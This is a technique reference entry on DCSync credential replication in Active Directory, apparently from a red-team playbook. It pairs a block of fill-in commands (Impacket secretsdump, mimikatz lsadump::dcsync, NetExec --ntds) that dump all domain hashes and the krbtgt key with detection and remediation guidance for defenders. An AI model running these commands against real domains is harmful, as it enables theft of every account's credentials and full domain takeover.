---
id: AD-DCSYNC
title: "DCSync Credential Replication"
category: active-directory
attack: ["T1003.006"]
platforms: ["windows", "linux", "ad"]
tags: ["dcsync", "replication", "mimikatz", "credentials"]
tools: ["mimikatz", "impacket", "netexec"]
risk: high
---
# DCSync Credential Replication

> **ATT&CK:** T1003.006 · **Category:** Active Directory · **Platforms:** windows, linux, ad · **OPSEC risk:** high

## Overview

DCSync abuses the Directory Replication Service (DRSUAPI) protocol to ask a Domain Controller to replicate account secrets — NT hashes, Kerberos keys, including the krbtgt hash — exactly as a real DC would during replication. It requires an account with the 'Replicating Directory Changes' / 'Replicating Directory Changes All' extended rights (held by Domain/Enterprise Admins, DCs, or any principal granted them via ACL abuse). It is the standard way to dump the entire domain's credentials and to obtain krbtgt for a Golden Ticket.

## Commands

```bash
# Impacket DCSync of all domain account hashes and Kerberos keys (no code on the DC).
secretsdump.py -just-dc <DOMAIN>/<USER>:'<PASSWORD>'@<DC_IP>
# Pull only the krbtgt hash (for Golden Ticket) — minimal, quieter replication.
secretsdump.py -just-dc-user <DOMAIN>/krbtgt <DOMAIN>/<USER>:'<PASSWORD>'@<DC_IP>
# Authenticate with a pass-the-hash instead of a password.
secretsdump.py -hashes <LMHASH>:<NTHASH> -just-dc <DOMAIN>/<USER>@<DC_IP>
# Mimikatz DCSync of a single account from a Windows host.
lsadump::dcsync /domain:<DOMAIN> /user:<DOMAIN>\krbtgt
# Mimikatz DCSync of every account to CSV.
lsadump::dcsync /domain:<DOMAIN> /all /csv
# Dump NTDS.dit secrets via NetExec (uses DRSUAPI/DCSync under the hood).
netexec smb <DC_IP> -u <USER> -p '<PASSWORD>' --ntds
```

## Detection & OPSEC

A DC receiving a DRSUAPI DsGetNCChanges (GetNCChanges) replication request from an IP/account that is NOT a Domain Controller is the canonical, high-fidelity indicator — legitimate replication only happens between DCs. On the DC this surfaces as event 4662 'An operation was performed on an object' referencing the replication control-access rights GUIDs (1131f6aa-9c07-11d1-f79f-00c04fc2dcd2 and 1131f6ad-9c07-11d1-f79f-00c04fc2dcd2) with a non-DC subject. Microsoft Defender for Identity raises 'Suspected DCSync attack'. Network sensors can flag DRSUAPI traffic from non-DC hosts. It is noisy by nature and should always alert.

## Remediation

Tightly restrict 'Replicating Directory Changes' / 'All' / 'In Filtered Set' rights to Domain Controllers and genuine replication/sync service accounts only; audit the domain-head DACL regularly for unexpected principals holding these rights (BloodHound 'DCSync' edge). Alert on 4662 with the replication GUIDs where the requester is not a DC, and on DRSUAPI replication sourced from non-DC IPs at the network layer. Rotate the krbtgt password twice (with the required interval) if domain compromise is suspected. Enforce the tiered admin model so that reaching an account with these rights requires compromising Tier 0.

## References

- https://attack.mitre.org/techniques/T1003/006/
- https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync
- https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/dcsync

